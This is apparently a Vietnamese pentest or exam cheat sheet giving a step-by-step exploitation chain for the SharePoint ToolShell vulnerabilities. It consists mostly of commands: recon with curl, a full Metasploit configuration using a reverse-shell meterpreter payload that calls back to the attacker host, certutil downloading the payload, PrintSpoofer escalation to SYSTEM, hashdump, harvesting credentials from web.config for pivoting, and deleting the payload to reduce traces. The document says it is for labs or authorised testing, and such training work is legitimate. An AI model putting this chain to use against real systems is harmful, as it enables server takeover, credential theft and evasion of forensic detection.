# Example Case: SharePoint ToolShell (CVE-2025-49704 / 49706 / 53770 / 53771)

> Chỉ dùng trong lab hoặc hệ thống được phép kiểm thử.
> Thay `<RHOST>`, `<LHOST>`, `<LPORT>` bằng giá trị thực. Không dùng IP thật của khách hàng trong note.

## 0. Điều kiện khai thác

- SharePoint Server on-premises (2016 / 2019 / Subscription Edition) chưa vá bản July 2025.
- Truy cập được `/_layouts/15/ToolPane.aspx` của farm.
- Kali chạy Metasploit; target phải kết nối ngược được tới `<LHOST>:<LPORT>`.
- Kết quả: code execution dưới tài khoản app pool của IIS (`IIS APPPOOL\...`), thường có sẵn `SeImpersonatePrivilege` → leo quyền lên `NT AUTHORITY\SYSTEM`.

## 1. Recon nhanh

```bash
nmap -sV -p 80,443 <RHOST>
```

Dấu hiệu SharePoint:

```bash
curl -sI http://<RHOST>/ | grep -i microsoftsharepointteamservices
curl -s http://<RHOST>/_layouts/15/start.aspx | grep -o '"siteClientTag":"[^"]*"'
```

- Dùng `https://` và thêm `-k` nếu site chỉ chạy TLS.
- `MicrosoftSharePointTeamServices` là header, có thể không phản ánh đúng patch level.
- `siteClientTag` trong `_spPageContextInfo` mới là version thật; module `check` dùng chính giá trị này.

## 2. Khai thác bằng Metasploit

```bash
msfconsole -q
```

```text
use exploit/windows/http/sharepoint_toolpane_rce
set RHOSTS <RHOST>
set RPORT 80
set SSL false
set PAYLOAD cmd/windows/http/x64/meterpreter/reverse_tcp
set LHOST <LHOST>
set LPORT <LPORT>
set ExitOnSession false
check
exploit -j
```

- `check` in ra version SharePoint và kết luận `Appears` (có khả năng dính) hoặc `Safe`.
- `check` báo `Safe` vẫn có thể sai nếu farm chưa chạy configuration update sau khi vá; đối chiếu lại `siteClientTag`.
- Module bật `FETCH_DELETE=true`: payload được target tải qua HTTP từ `<LHOST>:<FETCH_SRVPORT>` rồi tự xóa trên đĩa. Đường dẫn tải do payload sinh ngẫu nhiên; có thể ép bằng `FETCH_URIPATH`.
- Site chạy HTTPS: `set RPORT 443` + `set SSL true`.
- SharePoint nằm ở site con: `set TARGETURI /sites/<tên_site>`.
- Payload `cmd/windows/http/x64/meterpreter/reverse_tcp` cần target tải được file qua HTTP từ `<LHOST>`; nếu bị chặn, đổi sang `cmd/windows/generic` + `set CMD "powershell -enc <base64>"`.

### 2.1 `exploit -j` xong thì làm gì?

`-j` chạy exploit ở **background job**, msfconsole trả prompt ngay. Chuỗi phía sau:

1. Module gửi POST độc hại tới `/_layouts/15/ToolPane.aspx`.
2. `w3wp.exe` chạy command stager (mặc định `certutil`) tải payload từ `http://<LHOST>:8080/<random>`.
3. Payload chạy và gọi về `<LHOST>:<LPORT>` → Metasploit tạo session mới.

Theo dõi:

```text
jobs -l
sessions -l
sessions -i 1
```

- `jobs -l`: job exploit + handler còn sống.
- `sessions -l`: session xuất hiện sau vài giây; cột `ID` là số dùng cho `sessions -i`.
- `ExitOnSession false` giữ handler sống để nhận thêm session.
- `FETCH_SRVPORT` mặc định **8080**, phải reachable từ target (không chỉ 4444).
- `FETCH_SRVHOST` mặc định = `LHOST`; nếu Kali có nhiều IP, set đúng IP mà target gọi được.
- Không thấy session: `jobs -i 0` xem lỗi; `tcpdump -ni any port 8080 or port 4444`; thử `set PAYLOAD cmd/windows/generic` + `set CMD "ping -n 5 <LHOST>"` để xác nhận RCE.
- Dừng job: `jobs -k <id>`; xóa session: `sessions -k <id>`.

## 3. Session và kiểm tra quyền

```text
sessions -l
sessions -i 1
getuid
getprivs
shell
```

Trong shell:

```cmd
whoami
whoami /priv
```

Kỳ vọng: `iis apppool\<tên_app_pool>` (ví dụ `iis apppool\sharepoint`) hoặc `nt authority\network service`, kèm:

```text
SeImpersonatePrivilege        Impersonate a client after authentication  Enabled
```

Nếu quyền đang `Disabled` nhưng vẫn có trong token, Potato vẫn dùng được (tool tự bật).

## 4. Leo quyền bằng SeImpersonate

Sau khi có shell, kiểm tra:

```cmd
whoami
whoami /priv
```

Kỳ vọng: `iis apppool\<tên_app_pool>` (ví dụ `iis apppool\sharepoint`) hoặc `nt authority\network service`, có `SeImpersonatePrivilege` → leo lên SYSTEM.

Tóm tắt nhanh:

```text
upload /home/kali/Desktop/tool/train/exam/cheatseet/tool/PrintSpoofer64.exe C:\Windows\Temp\PrintSpoofer64.exe
shell
```

```cmd
cd C:\Windows\Temp
PrintSpoofer64.exe -i -c cmd
whoami
```

Kỳ vọng: `nt authority\system`.

Chi tiết đầy đủ (PrintSpoofer, GodPotato, JuicyPotatoNG, meterpreter SYSTEM, lỗi thường gặp): xem [seimpersonate_privesc.md](../../../seimpersonate_privesc.md).

## 5. Sau khi có SYSTEM

```text
getuid
hashdump
```

hoặc trong cmd:

```cmd
whoami
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

Ghi chú:
- `hashdump` cần quyền SYSTEM/Admin.
- SharePoint thường có credential trong `web.config`, `applicationHost.config`, `Microsoft.SharePoint.IdentityModel` → thu thập nếu cần pivot.
- Kiểm tra `SeImpersonatePrivilege` trước khi chạy Potato; nếu không có, quay lại enumerate token/service.

## 6. Lỗi thường gặp

| Hiện tượng | Nguyên nhân / xử lý |
|---|---|
| `check` báo `Safe` | Target đã vá hoặc không đọc được `siteClientTag`. Kiểm tra lại `/_layouts/15/start.aspx` bằng curl. |
| Exploit chạy nhưng không có session | `<LHOST>` không reachable từ target, firewall, hoặc payload bị AV chặn. Thử `cmd/windows/generic` + `CMD "powershell -enc ..."`. |

Lỗi khi chạy Potato (thiếu privilege, PrintSpoofer treo, `getsystem` fail): xem [seimpersonate_privesc.md](../../../seimpersonate_privesc.md#6-lỗi-thường-gặp).

## 7. Giải thích options (trả lời "tại sao")

### 7.1 Bảng options

`RPORT 80`, `SSL false`, `FETCH_DELETE true` là default của module; set tường minh để dễ đọc và tránh nhầm khi chuyển sang HTTPS.

| Option | Giá trị mẫu | Ý nghĩa | Tại sao / lưu ý |
|---|---|---|---|
| `RHOSTS` | `<RHOST>` | IP/hostname SharePoint | Module gửi POST tới `/_layouts/15/ToolPane.aspx` trên host này; có thể là CIDR/range |
| `RPORT` | `80` | Port web SharePoint | Phải đúng port site đang listen; HTTPS thì `443` |
| `SSL` | `false` | Dùng TLS hay không | `false` = HTTP thuần; `true` = TLS, thường đi với `RPORT 443` |
| `VHOST` | `<sharepoint_host>` | Host header | Cần khi IIS/SharePoint bind theo hostname hoặc SNI; thiếu có thể bị 404/400 |
| `TARGETURI` | `/` | Đường dẫn gốc site | Site con thì `/sites/<tên_site>`; module tự ghép `/_layouts/15/ToolPane.aspx` |
| `PAYLOAD` | `cmd/windows/http/x64/meterpreter/reverse_tcp` | Payload chạy sau khai thác | Module là `ARCH_CMD` nên chỉ nhận payload dạng command; đây là adapter tải meterpreter qua HTTP |
| `LHOST` | `<LHOST>` | IP Kali | Dùng cho callback meterpreter và (mặc định) server tải payload |
| `LPORT` | `<LPORT>` | Port handler | Phải trống và target gọi được |
| `ExitOnSession` | `false` | Giữ job sau session đầu | `false` để nhận thêm session; `true` (mặc định) dừng job khi có session |
| `FETCH_SRVHOST` | `<LHOST>` | IP server tải payload | Mặc định = `LHOST`; đổi nếu Kali nhiều IP hoặc đi qua pivot |
| `FETCH_SRVPORT` | `8080` | Port server tải payload | Phải reachable từ target; khác `LPORT` |
| `FETCH_COMMAND` | `CERTUTIL` | Lệnh tải payload | CERTUTIL có sẵn trên Windows; đổi `CURL` nếu cần |
| `FETCH_DELETE` | `true` | Xóa binary sau khi chạy | Giảm dấu vết trên đĩa |
| `FETCH_WRITABLE_DIR` | `%TEMP%` | Nơi lưu payload | Thư mục app pool ghi được |
| `FETCH_URIPATH` | (ngẫu nhiên) | Đường dẫn tải payload | Đặt cố định (ví dụ `payload.exe`) nếu muốn dễ debug |
| `AutoCheck` | `true` | Chạy `check` trước khi exploit | `false` nếu `check` báo `Unknown` nhưng biết chắc target dính |

### 7.2 Vì sao payload phải là `cmd/windows/...`

- Lỗ hổng là deserialization: gadget chain gọi `Process.Start` với **một chuỗi lệnh**. Module khai báo `Arch => [ARCH_CMD]`, `Platform => win`.
- `windows/x64/meterpreter/reverse_tcp` là payload **nhị phân**, không phải command → không dùng trực tiếp được.
- `cmd/windows/http/x64/meterpreter/reverse_tcp` là adapter: sinh một command ngắn (mặc định `certutil` tải file) rồi chạy meterpreter x64.
- Chọn `x64` vì `w3wp.exe` của SharePoint thường là 64-bit.
- `cmd/windows/generic` + `set CMD "..."` dùng khi chỉ cần chạy một lệnh/blind test (`ping`, `whoami`).

### 7.3 Hai kênh mạng phải thông

```text
Kali
  :8080  HTTP server   <── certutil tải payload ──  target
  :4444  handler       <── meterpreter callback ──  target
```

- `8080` = `FETCH_SRVPORT`, `4444` = `LPORT`; cả hai phải mở firewall và target route được tới.
- Chỉ mở 4444 → exploit chạy nhưng không có session vì target không tải được payload.
- Kiểm tra: `sudo ss -lntp | grep -E '8080|4444'`, `tcpdump -ni any port 8080 or port 4444`.

### 7.4 `check` làm gì và tại sao có thể sai

- Gửi `GET /_layouts/15/start.aspx`, regex lấy `siteClientTag`, so version với bảng vulnerable.
- Kết quả: `Appears` (có khả năng dính), `Safe`, hoặc `Unknown`.
- Sai khi: farm đã vá nhưng chưa chạy configuration update; WAF chặn; redirect; sai Host header; không tìm thấy `siteClientTag`.
- `check` **không** gửi payload và không tạo session.

### 7.5 `exploit -j` và các flag

- `-j`: chạy background job, trả prompt ngay.
- `-z`: không tự vào session khi session mở.
- `-i`: tự vào session (mặc định khi chạy foreground).
- `-j -z` hay dùng khi chạy nhiều target cùng lúc.
- Sau đó: `jobs -l`, `sessions -l`, `sessions -i <id>`.

### 7.6 Khi target nằm sau pivot

- `set Proxies socks5:<pivot_ip>:<port>` hoặc `route add <subnet> <session_id>`.
- `RHOSTS` là IP nội bộ của SharePoint.
- `LHOST`/`FETCH_SRVHOST` phải là IP mà target gọi được (thường là IP nội bộ phía pivot), không phải IP public của Kali.
- Lỗi hay gặp: exploit chạy nhưng callback/tải payload sai interface → không có session.

### 7.7 Mẫu trả lời nhanh

| Câu hỏi | Trả lời ngắn |
|---|---|
| Sao dùng `cmd/windows/http` mà không phải `windows/x64/meterpreter`? | Module là `ARCH_CMD`, gadget chỉ chạy được chuỗi lệnh; adapter tải meterpreter qua HTTP. |
| Sao cần mở port 8080? | `FETCH_SRVPORT` mặc định 8080, target dùng certutil tải payload từ đó. |
| Sao `check` báo `Safe` vẫn khai thác? | Version có thể chưa phản ánh configuration update; đối chiếu `siteClientTag` và thử trên lab. |
| Sao đặt `ExitOnSession false`? | Giữ handler sống để nhận nhiều session. |
| Sao `SSL false`? | Site chạy HTTP; nếu HTTPS đổi `SSL true` + `RPORT 443`. |
| Sao cần `VHOST`? | IIS/SharePoint bind theo hostname; thiếu Host header đúng sẽ 404/400. |
| Sao `LHOST` phải là IP nội bộ khi pivot? | Target phải route được tới IP đó để tải payload và callback. |
